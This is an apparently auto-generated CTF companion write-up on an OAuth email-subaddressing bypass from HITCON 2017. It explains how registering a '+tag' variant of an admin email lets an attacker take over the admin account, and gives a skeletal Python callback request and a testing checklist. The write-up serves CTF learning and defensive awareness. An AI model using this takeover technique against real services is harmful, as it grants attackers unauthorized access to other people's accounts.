# CTF Web - Auth & Access Control Attacks - OAuth Email Subaddressing Bypass (HITCON 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-926EBA4F5B8B658C`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#oauth-email-subaddressing-bypass-hitcon-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Email subaddressing (user+tag@domain.com) delivers to user@domain.com but is treated as a distinct string. OAuth providers that skip email ownership verification allow registering admin+anytag@domain.com as a new identity. The relying party normalizes the email (strips +tag) and maps it to the existing admin account.

## Concept

Apply the documented OAuth Email Subaddressing Bypass (HITCON 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented OAuth Email Subaddressing Bypass (HITCON 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Email subaddressing (user+tag@domain.com) delivers to user@domain.com but is treated as a distinct string. OAuth providers that skip email ownership verification allow registering
- OAuth Email Subaddressing Bypass (HITCON 2017)

## Tools

python, git

## Phases

### analysis: Recognize OAuth Email Subaddressing Bypass (HITCON 2017)

Email subaddressing (user+tag@domain.com) delivers to user@domain.com but is treated as a distinct string. OAuth providers that skip email ownership verification allow registering admin+anytag@domain.com as a new identity. The relying party normalizes the email (strips +tag) and maps it to the existing admin account.

### exploitation: OAuth Email Subaddressing Bypass (HITCON 2017)

Apply the documented oauth email subaddressing bypass (hitcon 2017) technique with challenge-specific parameters and inspect the result.

```python
import requests

# Scenario: OAuth provider (e.g., Dropbox) lets you register with any email
# without verifying ownership. Relying party maps OAuth email to its own users
# using normalized email (stripping the +tag portion).

# Step 1: Register with OAuth provider using subaddressed admin email
oauth_register_payload = {
    "email": "admin+attacker@example.com",   # delivers to admin@example.com
    "password": "attacker_password"
}
# Register on OAuth provider (if it allows self-registration without verification)

# Step 2: Initiate OAuth flow — get auth code for this "new" identity
# Step 3: Relying party receives email "admin+attacker@example.com"
# Step 4: Relying party normalizes: strips "+attacker" → "admin@example.com"
# Step 5: Looks up existing account for admin@example.com → grants attacker admin access

r = requests.get("http://target/oauth/callback",
                 params={"code": oauth_code, "state": state})
# Response: logged in as admin
```

### analysis: OAuth Email Subaddressing Bypass (HITCON 2017) (implementation 2)

Apply the documented oauth email subaddressing bypass (hitcon 2017) technique with challenge-specific parameters and inspect the result.

```bash
# 1. Find the admin email from public info (about page, git commits, signup errors)
# 2. Check if OAuth provider allows registration without email verification
# 3. Check if relying party normalizes emails before account lookup

# Test: register as "yourtestemail+x@gmail.com" via OAuth
# If you're logged into yourtestemail@gmail.com account → vulnerable
```

### analysis: OAuth Email Subaddressing Bypass (HITCON 2017) (implementation 3)

Apply the documented oauth email subaddressing bypass (hitcon 2017) technique with challenge-specific parameters and inspect the result.

**Expected:** user+tag@domain         → user@domain          (subaddressing, RFC 5321)
user.name@gmail.com     → username@gmail.com   (Gmail dot normalization)
USER@DOMAIN             → user@domain          (case folding)

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#oauth-email-subaddressing-bypass-hitcon-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
